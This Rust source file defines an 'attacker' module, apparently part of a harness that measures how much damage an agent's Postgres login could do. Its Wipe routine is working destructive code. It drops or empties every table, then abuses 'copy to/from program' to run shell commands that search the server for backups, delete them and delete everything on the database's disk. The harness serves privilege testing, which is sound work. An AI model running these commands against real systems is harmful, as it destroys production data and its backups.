//! The attacker. It gets the agent's login and nothing else.

use std::time::{Duration, Instant};

use anyhow::{Context, Result};
use serde::Serialize;
use tokio_postgres::error::SqlState;
use tokio_postgres::{Client, SimpleQueryMessage};

use crate::ship::ShipLogin;

/// Anything that can turn on the ship. v0.1 has one: a fixed script.
pub trait Mutineer {
    fn attack(&self, login: &ShipLogin, started: Instant) -> impl Future<Output = Result<Attack>> + Send;
}

#[derive(Clone, Debug, Serialize)]
pub struct Attack {
    /// The powers of the login that made the damage possible.
    pub access: Vec<String>,
    pub steps: Vec<Step>,
}

#[derive(Clone, Debug, Serialize)]
pub struct Step {
    /// Time since the attack began.
    #[serde(serialize_with = "crate::verdict::seconds")]
    pub at: Duration,
    pub action: String,
    pub outcome: StepOutcome,
}

#[derive(Clone, Debug, PartialEq, Eq, Serialize)]
#[serde(rename_all = "snake_case")]
pub enum StepOutcome {
    Done {
        detail: String,
    },
    /// Postgres said this login is not allowed to.
    Refused {
        reason: String,
    },
    /// It failed for another reason, such as the server dying halfway or a new order getting in the way.
    Broken {
        reason: String,
    },
}

/// Drops the tables, hunts down the backups, then wipes the disk under the database.
pub struct Wipe;

/// Lists every backup folder and change log file on the server.
const SEARCH: &str = r#"find / \( -path /proc -o -path /sys \) -prune -o -regextype posix-extended \( -name backup_label -o -regex ".*/[0-9A-F]{24}" \) -print 2>/dev/null || true"#;

/// Empties the disk that holds the database, and only that disk. Postgres may still be writing, so it
/// tries a few times.
const WIPE_DISK: &str = r#"disk=$(df --output=target "$PGDATA" | tail -n 1); test -n "$disk" && test "$disk" != / || exit 1; for try in 1 2 3 4 5; do find "$disk" -xdev -mindepth 1 -delete && exit 0; done; exit 1"#;

impl Mutineer for Wipe {
    async fn attack(&self, login: &ShipLogin, started: Instant) -> Result<Attack> {
        let client = login.connect().await.context("the attacker could not log in")?;
        let access = own_access(&client).await?;
        let mut steps = Vec::new();
        let mut record = |action: String, outcome: StepOutcome| {
            steps.push(Step {
                at: started.elapsed(),
                action,
                outcome,
            });
        };

        let sql = "select tablename::text, format('%I.%I', schemaname, tablename)
                   from pg_tables where schemaname = 'public' order by tablename desc";
        for row in client.query(sql, &[]).await? {
            let (name, quoted): (String, String) = (row.get(0), row.get(1));
            let outcome = attempt(&client, &format!("drop table {quoted} cascade")).await;
            let refused = matches!(outcome, StepOutcome::Refused { .. });
            record(format!("Drop table {name}"), outcome);
            if refused {
                let outcome = attempt(&client, &format!("delete from {quoted}")).await;
                record(format!("Delete every row in {name}"), outcome);
            }
        }

        attempt(&client, "create temp table found (path text)").await;
        let search = attempt(&client, &format!("copy found from program {}", literal(SEARCH))).await;
        let searched = matches!(search, StepOutcome::Done { .. });
        record("Search the server for backups".into(), search);
        if searched {
            for folder in backup_folders(&client).await? {
                let delete = format!("find {} -xdev -delete", shell_word(&folder));
                let sql = format!("copy (select 1) to program {}", literal(&delete));
                let outcome = attempt(&client, &sql).await;
                record(format!("Delete the backup in {folder}"), outcome);
            }
        }

        let wipe = format!("copy (select 1) to program {}", literal(WIPE_DISK));
        record("Wipe the database's disk".into(), attempt(&client, &wipe).await);
        Ok(Attack { access, steps })
    }
}

async fn own_access(client: &Client) -> Result<Vec<String>> {
    let sql = "select rolsuper, has_table_privilege('orders', 'delete')
               from pg_roles where rolname = current_user";
    let row = client.query_one(sql, &[]).await?;
    let (superuser, can_delete) = (row.get(0), row.get(1));
    let power = match (superuser, can_delete) {
        (true, _) => "the app login is a database superuser",
        (false, true) => "the app login can delete every order",
        (false, false) => return Ok(vec![]),
    };
    Ok(vec![power.to_string()])
}

async fn attempt(client: &Client, sql: &str) -> StepOutcome {
    match client.simple_query(sql).await {
        Ok(messages) => {
            let rows = messages.iter().find_map(|message| match message {
                SimpleQueryMessage::CommandComplete(rows) => Some(*rows),
                _ => None,
            });
            StepOutcome::Done {
                detail: format!("{} rows", rows.unwrap_or(0)),
            }
        }
        Err(error) => {
            let reason = match error.as_db_error() {
                Some(answer) => answer.message().to_string(),
                None => error.to_string(),
            };
            if error.code() == Some(&SqlState::INSUFFICIENT_PRIVILEGE) {
                StepOutcome::Refused { reason }
            } else {
                StepOutcome::Broken { reason }
            }
        }
    }
}

async fn backup_folders(client: &Client) -> Result<Vec<String>> {
    let live: String = client.query_one("show data_directory", &[]).await?.get(0);
    let rows = client.query("select path from found", &[]).await?;
    Ok(folders(rows.iter().map(|row| row.get(0)), &live))
}

/// The outermost folders holding the files, leaving out the running database itself.
fn folders<'a>(files: impl Iterator<Item = &'a str>, live: &str) -> Vec<String> {
    let inside = |path: &str, folder: &str| {
        path.strip_prefix(folder)
            .is_some_and(|rest| rest.starts_with('/'))
    };
    let mut parents: Vec<&str> = files
        .filter(|file| !inside(file, live))
        .filter_map(|file| file.rsplit_once('/').map(|(folder, _)| folder))
        .filter(|folder| !folder.is_empty())
        .collect();
    parents.sort_unstable();
    let mut kept: Vec<String> = Vec::new();
    for folder in parents {
        if !kept.iter().any(|outer| outer == folder || inside(folder, outer)) {
            kept.push(folder.to_string());
        }
    }
    kept
}

fn literal(text: &str) -> String {
    format!("'{}'", text.replace('\'', "''"))
}

fn shell_word(text: &str) -> String {
    format!("'{}'", text.replace('\'', r"'\''"))
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn only_backup_folders_outside_the_live_database_are_targets() {
        let files = [
            "/data/pgdata/pg_wal/000000010000000000000004",
            "/data/pgdata/backup_label",
            "/data/pgdata-copy/backup_label",
            "/data/backups/base/pg_wal/000000010000000000000002",
            "/data/backups/base/backup_label",
            "/data/backups/wal/000000010000000000000001",
            "/data/backups/wal/000000010000000000000002",
            "/backup_label",
        ];
        assert_eq!(
            folders(files.into_iter(), "/data/pgdata"),
            ["/data/backups/base", "/data/backups/wal", "/data/pgdata-copy"]
        );
    }

    #[test]
    fn paths_cannot_break_out_of_their_quotes() {
        assert_eq!(shell_word("/a'b"), r"'/a'\''b'");
        assert_eq!(literal("it's"), "'it''s'");
    }
}
